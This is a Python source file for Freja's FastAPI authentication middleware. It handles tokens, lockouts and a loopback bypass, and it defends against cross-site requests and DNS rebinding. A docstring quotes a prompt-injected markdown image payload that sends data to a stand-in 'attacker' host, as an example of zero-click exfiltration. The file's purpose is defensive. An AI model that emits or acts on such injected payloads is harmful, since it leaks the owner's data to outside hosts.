"""Authentication middleware for protecting Freja's API endpoints."""

import ipaddress
import logging
import os
import secrets
import time
from collections import defaultdict
import jwt

from fastapi import Request
from fastapi.responses import JSONResponse
from starlette.middleware.base import BaseHTTPMiddleware
from backend.config import JWT_SECRET, JWT_ALGORITHM
from backend.database import get_api_key
from backend.origins import is_allowed_origin, is_trusted_host
from urllib.parse import urlparse

logger = logging.getLogger("freja.auth")

# OAuth provider redirect endpoints are hit directly by the browser navigating away
# from the provider (Google/Strava), so no custom X-Freja-Token header can be attached.
# These are safe to exempt: they only accept a one-time authorization `code` and exchange
# it server-side; they don't expose or mutate secrets by themselves.
AUTH_EXEMPT_PATHS = {
    "/api/google_calendar/callback",
    "/api/auth/register",
    "/api/auth/login"
}

# In-memory sliding-window rate limiter for failed auth attempts, keyed by client IP.
# Freja runs as a single local/self-hosted process, so a non-persistent, non-distributed
# limiter is sufficient: it resets on restart, but stops a sustained brute-force attempt
# against the access token for as long as the server keeps running.
FAILED_ATTEMPT_WINDOW_SECONDS = 300
FAILED_ATTEMPT_THRESHOLD = 10
LOCKOUT_SECONDS = 300

_failed_attempts = defaultdict(list)  # ip -> [failure timestamps]
_locked_until = {}  # ip -> unix timestamp when the lockout lifts
# Hard cap on tracked addresses so a flood of one-off failures from many addresses cannot grow
# these maps without bound (#78, #92). Oldest entries are evicted first.
MAX_TRACKED_ADDRESSES = 5000


def reset_auth_lockout():
    """Resets in-memory lockout state between unit tests."""
    _failed_attempts.clear()
    _locked_until.clear()


def _trusted_proxies() -> set[str]:
    raw = os.environ.get("FREJA_TRUSTED_PROXIES", "")
    return {item.strip() for item in raw.split(",") if item.strip()}


def _client_ip(request: Request) -> str:
    host = request.client.host if request.client else "unknown"
    if host.startswith("::ffff:"):
        host = host[7:]
    trusted = _trusted_proxies()
    if host in trusted:
        # Proxies such as nginx APPEND the address they saw, so the leftmost entries are
        # whatever the client sent. Walk from the right and take the first hop that is not
        # one of our own proxies (#41).
        xff = (request.headers.get("x-forwarded-for") or "").strip()
        if xff:
            hops = [h.strip() for h in xff.split(",") if h.strip()]
            for hop in reversed(hops):
                if hop not in trusted:
                    return hop
        xri = (request.headers.get("x-real-ip") or "").strip()
        if xri:
            return xri
    return host


FORWARDING_HEADERS = ("x-forwarded-for", "forwarded", "x-real-ip", "x-forwarded-host")


def is_browser_cross_site(request: Request) -> bool:
    """True when a request looks like it was driven by a hostile web page in a browser.

    The loopback bypass trusts the TCP peer address only, but a browser on the user's own
    machine connects from 127.0.0.1 on behalf of ANY web page it has open. Two attacks
    therefore reached the bypass: a cross-site "simple" POST (text/plain body, no preflight;
    the JSON routes parse the body regardless of Content-Type) and DNS rebinding (the page's
    own hostname re-resolves to 127.0.0.1, making it same-origin). Browsers always attach an
    Origin on cross-site POSTs and the Host header carries the rebound hostname, so both
    are checked here.
    """
    if request.headers.get("sec-fetch-site", "").lower() == "cross-site":
        return True
    origin = request.headers.get("origin")
    if origin is not None and not is_allowed_origin(origin, request):
        return True
    host = (request.headers.get("host") or "").strip()
    if host:
        try:
            hostname = urlparse(f"//{host}").hostname
        except ValueError:
            return True
        if not is_trusted_host(hostname or ""):
            return True
    return False


def _is_loopback_hostname(hostname: str) -> bool:
    hostname = (hostname or "").strip().lower().strip("[]")
    if hostname == "localhost":
        return True
    try:
        return ipaddress.ip_address(hostname).is_loopback
    except ValueError:
        return False


def _loopback_host_and_origin(request: Request) -> bool:
    """Host (and Origin, when present) name this machine's loopback interface.

    The loopback bypass used the CORS notion of "trusted", which includes `*.local` and LAN
    ranges. A LAN attacker could answer mDNS for `attacker.local`, let the owner's browser
    load it and then rebind the name to 127.0.0.1: the page became same-origin with a trusted
    Host and read the master token (#141). The bypass now requires a loopback name."""
    host = (request.headers.get("host") or "").strip()
    try:
        if not host or not _is_loopback_hostname(urlparse(f"//{host}").hostname or ""):
            return False
    except ValueError:
        return False
    origin = request.headers.get("origin")
    if origin is not None:
        try:
            if not _is_loopback_hostname(urlparse(origin).hostname or ""):
                return False
        except ValueError:
            return False
    return True


def _bypass_enabled() -> bool:
    return os.environ.get("FREJA_ALLOW_LOCALHOST_BYPASS", "").lower() in ("true", "1", "yes")


def is_browser_driven_loopback(request: Request) -> bool:
    """A loopback request (bypass on, no proxy) that a web page in the owner's browser is
    driving - cross-site, rebinding or a non-loopback Host. Such requests never count toward
    the lockout, whatever credentials they carry, so a hostile page can't lock the owner out
    of their own HUD (#116, #145)."""
    return (
        _bypass_enabled()
        and _client_ip(request) in ("127.0.0.1", "::1", "localhost")
        and not any(h in request.headers for h in FORWARDING_HEADERS)
        and (is_browser_cross_site(request) or not _loopback_host_and_origin(request))
    )


def _token_matches(token_val: str, expected_val: str) -> bool:
    """Constant-time compare on bytes: compare_digest raises TypeError for non-ASCII str,
    which turned `X-Freja-Token: é` into an uncounted 500 (#129)."""
    return secrets.compare_digest(
        (token_val or "").encode("utf-8", "surrogateescape"),
        (expected_val or "").encode("utf-8", "surrogateescape"),
    )


def is_local_bypass(request: Request) -> bool:
    """True only for a genuine loopback caller with the bypass explicitly enabled.

    A reverse proxy on the same host makes every remote request arrive from 127.0.0.1, which
    would otherwise skip authentication entirely (issue #4). A proxy normally adds a
    forwarding header, so a request carrying one is never treated as a local caller.
    """
    if not _bypass_enabled():
        return False
    if any(h in request.headers for h in FORWARDING_HEADERS):
        return False
    if _client_ip(request) not in ("127.0.0.1", "::1", "localhost"):
        return False
    if is_browser_subresource_or_navigation(request):
        return False
    return not is_browser_cross_site(request) and _loopback_host_and_origin(request)


# Fetch destinations the HUD itself uses for /api/ calls: fetch()/XHR send "empty" (or, in
# older browsers, no Sec-Fetch-Dest at all).
_API_FETCH_DESTS = ("", "empty")


def is_browser_subresource_or_navigation(request: Request) -> bool:
    """True for a same-origin request the browser made for an element or a navigation.

    The HUD calls /api/ only through fetch(), so an <img>/<script>/<iframe>/<link> or a
    clicked link pointing at /api/... was injected - e.g. a prompt-injected markdown image
    `![x](/api/system/ollama-models?base_url=https://attacker/<data>)` that would otherwise
    run as the owner without a token and make the backend fetch an attacker URL (zero-click
    exfiltration, follow-up to #142). A URL the owner typed into the address bar
    (Sec-Fetch-Site: none) is still allowed.
    """
    dest = request.headers.get("sec-fetch-dest", "").strip().lower()
    if dest in _API_FETCH_DESTS:
        return False
    site = request.headers.get("sec-fetch-site", "").strip().lower()
    if dest == "document" and site == "none":
        return False
    return True


def _is_locked_out(ip: str) -> bool:
    unlock_at = _locked_until.get(ip)
    if unlock_at is None:
        return False
    if time.time() >= unlock_at:
        _locked_until.pop(ip, None)
        _failed_attempts.pop(ip, None)
        return False
    return True


def _prune_tracking(now: float) -> None:
    """Drops expired entries and, if still over the cap, the oldest ones (#78, #92)."""
    for tracked_ip in list(_failed_attempts.keys()):
        valid = [t for t in _failed_attempts[tracked_ip] if now - t < FAILED_ATTEMPT_WINDOW_SECONDS]
        if valid:
            _failed_attempts[tracked_ip] = valid
        else:
            _failed_attempts.pop(tracked_ip, None)
    for locked_ip, unlock_at in list(_locked_until.items()):
        if unlock_at <= now:
            _locked_until.pop(locked_ip, None)
    if len(_failed_attempts) > MAX_TRACKED_ADDRESSES:
        by_age = sorted(_failed_attempts, key=lambda k: _failed_attempts[k][-1])
        for stale_ip in by_age[: len(_failed_attempts) - MAX_TRACKED_ADDRESSES]:
            _failed_attempts.pop(stale_ip, None)
    if len(_locked_until) > MAX_TRACKED_ADDRESSES:
        by_unlock = sorted(_locked_until, key=_locked_until.get)
        for stale_ip in by_unlock[: len(_locked_until) - MAX_TRACKED_ADDRESSES]:
            _locked_until.pop(stale_ip, None)


def _record_failure(ip: str, path: str):
    now = time.time()
    _prune_tracking(now)

    attempts = _failed_attempts[ip]
    attempts.append(now)
    logger.warning("Freja auth: rejected request from %s to %s (invalid or missing token)", ip, path)
    if len(attempts) >= FAILED_ATTEMPT_THRESHOLD:
        _locked_until[ip] = now + LOCKOUT_SECONDS
        logger.warning(
            "Freja auth: locking out %s for %ss after %d failed attempts in the last %ss",
            ip, LOCKOUT_SECONDS, len(attempts), FAILED_ATTEMPT_WINDOW_SECONDS
        )


def _record_success(ip: str):
    _failed_attempts.pop(ip, None)
    _locked_until.pop(ip, None)


def _cors_response(request: Request, status_code: int, content: dict, headers: dict = None) -> JSONResponse:
    """Builds an error response, echoing the Origin back only when it is actually trusted.

    This reflected whatever Origin the caller sent (issue #41). These responses are rejections,
    so the body is not sensitive, but reflecting an arbitrary origin still tells a hostile page
    that Freja is running here and hands it a readable response to probe with. An untrusted
    origin now simply gets no CORS headers, and the browser drops the response.
    """
    res_headers = {}
    origin = request.headers.get("origin")
    if origin and is_allowed_origin(origin, request):
        res_headers = {
            "Access-Control-Allow-Origin": origin,
            "Access-Control-Allow-Methods": "*",
            "Access-Control-Allow-Headers": "*",
            "Vary": "Origin",
        }
    if headers:
        res_headers.update(headers)
    return JSONResponse(status_code=status_code, content=content, headers=res_headers)


def _user_is_active(user_id: int) -> bool:
    from backend.database import get_db_session
    from backend.models import User
    with get_db_session() as db:
        return db.query(User).filter(User.id == user_id, User.is_active == 1).first() is not None


class FrejaAuthMiddleware(BaseHTTPMiddleware):
    async def dispatch(self, request: Request, call_next):
        path = request.url.path
        normalized_path = path.rstrip("/")

        # 1. Bypass auth for CORS preflight (OPTIONS), non-API endpoints, /api/auth/ routes, and OAuth redirects.
        # Only the explicit AUTH_EXEMPT_PATHS skip auth - not the whole /api/auth/ prefix, which
        # would leave /api/auth/me as an un-rate-limited token oracle (#37).
        if request.method == "OPTIONS" or not path.startswith("/api/") or normalized_path in AUTH_EXEMPT_PATHS:
            return await call_next(request)

        ip = _client_ip(request)

        # 1.5 IP whitelist check (Always allow loopback, otherwise check allowed_ips whitelist)
        try:
            allowed_ips_str = get_api_key('freja_allowed_ips')
        except Exception:
            allowed_ips_str = None

        if allowed_ips_str:
            allowed_ips = [x.strip() for x in allowed_ips_str.split(',') if x.strip()]
            if allowed_ips:
                if ip not in ("127.0.0.1", "::1", "localhost") and ip not in allowed_ips:
                    logger.warning("Freja auth: rejected request from non-whitelisted IP %s", ip)
                    return _cors_response(
                        request=request,
                        status_code=403,
                        content={"detail": f"Forbidden: IP address {ip} is not in the allowed list."}
                    )

        # 2. Reject outright if this client has too many recent failed attempts.
        if _is_locked_out(ip):
            return _cors_response(
                request=request,
                status_code=429,
                content={"detail": "Too many failed authentication attempts. Try again later."},
                headers={"Retry-After": str(LOCKOUT_SECONDS)}
            )

        # 3. Allow local loopback requests (127.0.0.1 / ::1 / localhost) only if the bypass is
        #    explicitly enabled. Both conditions are required, and the default is OFF.
        #
        #    This was briefly `ip in (...) or bypass_env in (...)` with the env var defaulting
        #    to "true". Because the operands are OR-ed, the second one was satisfied for every
        #    request, so the IP test never mattered and the middleware authenticated *all*
        #    callers from *any* address - combined with `GET /api/keys?unmask=true` and the
        #    wildcard CORS policy, that exposed every stored secret to anyone who could reach
        #    the port. Keep this an AND, and keep the default off.
        if is_local_bypass(request):
            _record_success(ip)
            return await call_next(request)

        # 3b. A loopback request that only failed the bypass because a browser page is driving
        #     it (cross-site / DNS rebinding) is rejected outright and NOT counted as a failed
        #     login: otherwise a hostile page could trip the lockout for 127.0.0.1 and lock the
        #     real user out of their own HUD.
        browser_driven = is_browser_driven_loopback(request)
        if (
            browser_driven
            and not request.headers.get("Authorization")
            and not request.headers.get("X-Freja-Token")
        ):
            logger.warning("Freja auth: blocked cross-site/rebinding request to %s", path)
            return JSONResponse(status_code=403, content={"detail": "Forbidden: cross-site request to the local backend."})

        def record_failure():
            # Browser-driven loopback requests carrying junk credentials are rejected but not
            # counted (#145).
            if browser_driven:
                logger.warning("Freja auth: rejected browser-driven loopback request to %s (not counted)", path)
            else:
                _record_failure(ip, path)

        # 4. Check for Bearer JWT token or X-Freja-Token header / 'token' query param
        auth_header = request.headers.get("Authorization")
        if auth_header and auth_header.startswith("Bearer "):
            token_str = auth_header[7:].strip()
            try:
                payload = jwt.decode(token_str, JWT_SECRET, algorithms=[JWT_ALGORITHM])
                # The token must belong to an existing, active account (issue #3).
                if not _user_is_active(int(payload.get("sub"))):
                    raise ValueError("inactive or unknown user")
                _record_success(ip)
                return await call_next(request)
            except Exception:
                record_failure()
                return _cors_response(
                    request=request,
                    status_code=401,
                    content={"detail": "Unauthorized: Invalid or expired Bearer token."}
                )

        # Header only: a token in the URL leaks into server/proxy logs, browser history and Referer.
        token = request.headers.get("X-Freja-Token")

        try:
            expected_token = get_api_key('freja_access_token')
        except Exception:
            # Fail closed if the DB is temporarily locked/busy during initialization/migration.
            expected_token = None

        token_val = token.strip() if token else ""
        expected_val = expected_token if expected_token else ""

        if not expected_token or not token or not _token_matches(token_val, expected_val):
            record_failure()
            return _cors_response(
                request=request,
                status_code=401,
                content={"detail": "Unauthorized: Invalid or missing Freja Access Token."}
            )

        _record_success(ip)
        return await call_next(request)

